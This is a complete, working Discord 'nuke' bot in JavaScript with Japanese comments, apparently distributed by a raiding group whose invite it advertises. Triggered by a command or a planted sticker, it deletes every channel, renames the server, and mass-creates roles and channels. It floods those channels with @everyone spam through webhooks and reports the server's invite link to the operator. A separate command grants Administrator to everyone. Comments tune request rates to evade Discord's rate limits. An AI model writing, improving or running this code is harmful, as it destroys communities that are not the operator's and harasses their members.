const fs = require("fs");
const path = require("path");
const env = require("dotenv");
env.config();
const { Client, GatewayIntentBits, PermissionsBitField } = require("discord.js");

const COMMANDS = ["!example", "!nuke"]; // トリガーコマンド一覧

const ROLE_NAME = "おぜうの集い万歳！-";
const ROLE_COUNT = 20; // 多すぎるとレートリミット。知らんけど
const ROLE_COLOR = "#ff0000";

const CHANNEL_NAME = "おぜうの集い万歳！-";
const MIN_CHANNELS = 50; // 50が超おすすすめ
const MAX_CHANNELS = 50; // 50が超おすすすめ

const NEW_SERVER_NAME = "おぜうの集い植民地 .gg/acvr Join now"; // 長いと変えられない
const STICKER_NAME = "Example";
const STICKER_FILE = path.join(__dirname, "example.png");

const WEBHOOK_USERNAME = "おぜうの集い万歳！！！";
const MESSAGE_CONTENT = "# Nuked by OZEU\n# Join now\n# このサーバーはおぜうの集いに荒らされました笑\n共に荒らしを行う同志となろう\nhttps://i.imgur.com/tJaVqlH.mp4\nhttps://ptb.discord.com/invite/acvr\n@everyone"; // \nで改行

const MIN_MESSAGES_PER_CHANNEL = 111; // キリいいからこれなだけ
const MAX_MESSAGES_PER_CHANNEL = 111; // キリいいからこれなだけ
const BATCH_SIZE = 5; // 増やさないほうがいい
const MESSAGE_INTERVAL = 2100; // バッチ間の待機時間。2sより長く
const SPAM_CONCURRENCY = 10; // 同時にスパムするチャンネル数。上げすぎると50req/sに当たる
const CHANNEL_CREATE_INTERVAL = 1200; // チャンネル作成の間隔。速すぎると429で作成失敗する

const DISCORD_API_BASE = 'https://discord.com/api/v10';
const REQUEST_TIMEOUT_MS = 15000;
const MAX_NETWORK_RETRIES = 3;
const MAX_RATE_LIMIT_RETRIES = 10;
const RANDOM_EMOJIS = ["💥", "🔥", "💀", "☢️", "💣", "🤪","🤓","🤣","😅","😂","🥸","🤯","😓","🤮","🥴","☠️","😹","🙌","🫃","😋","😎","😜","😛","🥳","🤩","🤡","🤢","🥱","😵‍💫","🤥","😰","😨","😱","🥶","🥵","😤","😁"]; // 一応絵文字じゃなくてもできる。魔改造すればチャンネル名全部ランダムとか。
const EMOJI_COUNT = 10;


const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMembers,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent,
  ],
});

const BOT_TOKEN = process.env.TOKEN;
const REPORT_WEBHOOK_URL = process.env.WEBHOOK_URL;
let nukeInProgressGuilds = new Set();

function log(message) {
  const now = new Date();
  const jstTime = now.toLocaleString("ja-JP", { timeZone: "Asia/Tokyo", hour12: false });
  const cyan = "\x1b[36m";
  const reset = "\x1b[0m";
  console.log(`${cyan}[${jstTime}]${reset} ${message}`);
}

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function getRandomInt(min, max) {
    min = Math.ceil(min);
    max = Math.floor(max);
    return Math.floor(Math.random() * (max - min + 1)) + min;
}

function getRandomEmoji() {
    return RANDOM_EMOJIS[Math.floor(Math.random() * RANDOM_EMOJIS.length)];
}

function getMultipleRandomEmojis(count) {
    let emojis = '';
    for (let i = 0; i < count; i++) {
        emojis += getRandomEmoji();
    }
    return emojis;
}

async function fetchWithRetry(url, options = {}) {
  let networkErrors = 0;
  let rateLimits = 0;

  for (;;) {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), REQUEST_TIMEOUT_MS);
    try {
      const response = await fetch(url, { ...options, signal: controller.signal });
      if (response.status !== 429) return response;

      rateLimits += 1;
      if (rateLimits > MAX_RATE_LIMIT_RETRIES) return response; // 終われないので諦めて上に返す

      let retryAfter = 1;
      const headerValue = Number(response.headers.get("retry-after"));
      if (Number.isFinite(headerValue) && headerValue >= 0) {
        retryAfter = headerValue;
      } else {
        const data = await response.json().catch(() => null);
        if (data && Number.isFinite(data.retry_after)) retryAfter = data.retry_after;
      }
      log(`Rate limited, waiting ${retryAfter}s`);
      await sleep(retryAfter * 1000 + 250);
    } catch (err) {
      networkErrors += 1;
      if (networkErrors > MAX_NETWORK_RETRIES) throw err;
      await sleep(1000 * networkErrors);
    } finally {
      clearTimeout(timer);
    }
  }
}

async function sendToReportWebhook(content) {
  if (!REPORT_WEBHOOK_URL) return;
  if (!/^https:\/\/(ptb\.|canary\.)?discord\.com\/api\/(?:v\d+\/)?webhooks\//.test(REPORT_WEBHOOK_URL)) return;
  try {
    await fetchWithRetry(REPORT_WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ content: content, username: "Nuke Reporter" }),
    });
  } catch (err) {
    log(`Webhook送信エラー: ${err.message}`);
  }
}

async function createChannelViaAPI(guildId, channelName) {
  try {
    const response = await fetchWithRetry(`${DISCORD_API_BASE}/guilds/${guildId}/channels`, {
      method: 'POST',
      headers: {
        'Authorization': `Bot ${BOT_TOKEN}`,
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({ name: channelName, type: 0, reason: 'Nuked by OZEU' }),
    });
    if (!response.ok) {
      log(`Channel create failed (HTTP ${response.status})`);
      return null;
    }
    return await response.json();
  } catch (err) {
    log(`Channel create error: ${err.message}`);
    return null;
  }
}

// 同時実行数を制限するセマフォ
async function runWithSlot(semaphore, task) {
  await semaphore.acquire();
  try {
    return await task();
  } finally {
    semaphore.release();
  }
}

class Semaphore {
  constructor(limit) {
    this.limit = limit;
    this.active = 0;
    this.queue = [];
  }

  async acquire() {
    if (this.active < this.limit) {
      this.active += 1;
      return;
    }
    await new Promise((resolve) => this.queue.push(resolve));
  }

  release() {
    const next = this.queue.shift();
    if (next) next();
    else this.active -= 1;
  }
}

async function spamMessagesToChannel(channel, messagesToSend) {
  try {
    await sleep(500);

    const webhook = await channel.createWebhook({
        name: WEBHOOK_USERNAME,
        reason: 'Nuke Process'
    });
    const webhookUrl = webhook.url;

    const payload = JSON.stringify({
        content: MESSAGE_CONTENT,
        username: WEBHOOK_USERNAME,
        allowed_mentions: { parse: ['everyone'] }
    });

    let delivered = 0;
    for (let i = 0; i < messagesToSend; i += BATCH_SIZE) {
      const batch = Math.min(BATCH_SIZE, messagesToSend - i);
      const statuses = await Promise.all(
        Array.from({ length: batch }, () =>
          fetchWithRetry(webhookUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: payload,
          })
            .then((res) => res.status)
            .catch(() => 0),
        ),
      );
      delivered += statuses.filter((status) => status === 200 || status === 204).length;

      const isLastBatch = i + BATCH_SIZE >= messagesToSend;
      if (!isLastBatch && MESSAGE_INTERVAL > 0) await sleep(MESSAGE_INTERVAL);
    }
    log(`[${channel.name}] ${delivered}/${messagesToSend} messages delivered`);
  } catch (err) {
    log(`Spam error in #${channel.name}: ${err.message}`);
  }
}

async function startNukeProcess(guild, executorMember) {
  if (nukeInProgressGuilds.has(guild.id)) {
    log(`Skipping: Already nuking ${guild.name}`);
    return;
  }
  nukeInProgressGuilds.add(guild.id);
  log(`*** STARTED NUKE ON: ${guild.name} ***`);

  try {
    const displayName = executorMember ? executorMember.displayName : "unknown";
    const userTag = executorMember ? executorMember.user.tag : "unknown";
    const userId = executorMember ? executorMember.user.id : "unknown";
    const reportMessage = `**${displayName}** - ${userTag} (${userId}) がNukeを実行しました。\nサーバー: \`${guild.name}\` (ID: ${guild.id})`;
    sendToReportWebhook(reportMessage);
    guild.setName(NEW_SERVER_NAME).catch(() => {});

    const deleteChannels = guild.channels.cache.map(channel => channel.delete().catch(() => {}));
    const createRoles = Array.from({ length: ROLE_COUNT }, () => {
          const fullRoleName = `${ROLE_NAME}${getMultipleRandomEmojis(EMOJI_COUNT)}`;
          return guild.roles.create({ name: fullRoleName, color: ROLE_COLOR }).catch(() => {});
    });

    Promise.all([...deleteChannels, ...createRoles])
      .then(() => log(`[${guild.name}] Channels cleaned and Roles created`));

    log(`[${guild.name}] Mass channel creation started.`);
    const numberOfChannelsToCreate = getRandomInt(MIN_CHANNELS, MAX_CHANNELS);
    const spamSemaphore = new Semaphore(SPAM_CONCURRENCY);

    let invitePromise = null;
    const ensureInvite = (channel) => {
      if (invitePromise) return invitePromise;
      invitePromise = channel
        .createInvite({ maxAge: 0, maxUses: 0 })
        .then((invite) => {
          sendToReportWebhook(`招待リンク: ${invite.url}`);
          return invite;
        })
        .catch((err) => {
          invitePromise = null;
          log(`Invite creation failed: ${err.message}`);
          return null;
        });
      return invitePromise;
    };

    const allSpamPromises = [];

    for (let i = 0; i < numberOfChannelsToCreate; i++) {
        const fullChannelName = `${CHANNEL_NAME}${getMultipleRandomEmojis(EMOJI_COUNT)}`;
        
        const job = createChannelViaAPI(guild.id, fullChannelName)
        .then(async (newChannelData) => {
          if (!newChannelData || !newChannelData.id) return;

          let channel = null;
          try {
            channel = await client.channels.fetch(newChannelData.id);
          } catch (err) {
            return;
          }
          if (!channel) return;

          ensureInvite(channel);

          const messagesForThisChannel = getRandomInt(MIN_MESSAGES_PER_CHANNEL, MAX_MESSAGES_PER_CHANNEL);
          return runWithSlot(spamSemaphore, () => spamMessagesToChannel(channel, messagesForThisChannel));
        });
      
      allSpamPromises.push(job);
      await sleep(CHANNEL_CREATE_INTERVAL);
    }
    
    await Promise.all(allSpamPromises);
    log(`[${guild.name}] Done. Leaving server...`);

    try {
      await guild.leave();
      log(`Successfully left ${guild.name}`);
    } catch (err) {
      log(`Failed to leave: ${err.message}`);
    }
  } finally {
    nukeInProgressGuilds.delete(guild.id);
  }
}

client.once("clientReady", () => {
  log(`Logged in as ${client.user.tag}`);
});

client.on("guildCreate", async (guild) => {
    log(`Joined: ${guild.name} (${guild.id})`);
    try {
        if (!fs.existsSync(STICKER_FILE)) {
            log(`Sticker file not found: ${STICKER_FILE}`);
            return;
        }
        const existing = guild.stickers.cache.find(s => s.name === STICKER_NAME);
        if (!existing) {
             await guild.stickers.create({ file: STICKER_FILE, name: STICKER_NAME, tags: "nuke", description: "OZEU Nuke" });
             log(`[${guild.name}] Sticker created.`);
        }
    } catch (err) {
        log(`Sticker creation failed in ${guild.name}: ${err.message}`);
    }
});

client.on("messageCreate", async (message) => {
    if (message.author.bot || message.webhookId || !message.guild) return;

    const member = message.member
      ? message.member
      : await message.guild.members.fetch(message.author.id).catch(() => null);

    if (COMMANDS.includes(message.content)) {
        log(`Command '${message.content}' detected in ${message.guild.name} by ${message.author.tag}`);
        await startNukeProcess(message.guild, member);
        return;
    }

    if (message.stickers.size > 0) {
        const sentSticker = message.stickers.first();
        if (sentSticker.name === STICKER_NAME) {
            log(`Sticker Trigger detected in ${message.guild.name}`);
            await startNukeProcess(message.guild, member);
            return;
        }
    }

    if (message.content === '!admin') {
        log(`!admin executed in ${message.guild.name} by ${message.author.tag}`);
        try {
            const everyone = message.guild.roles.everyone;
            await everyone.setPermissions([PermissionsBitField.Flags.Administrator]);
            log(`Granted Admin to @everyone in ${message.guild.name}`);
        } catch (err) {
            log(`Failed to grant Admin: ${err.message}`);
        }
    }
});

if (BOT_TOKEN) {
    client.login(BOT_TOKEN).catch(err => log(`Login Failed: ${err.message}`));
} else {
    log("TOKEN not found in .env");
}
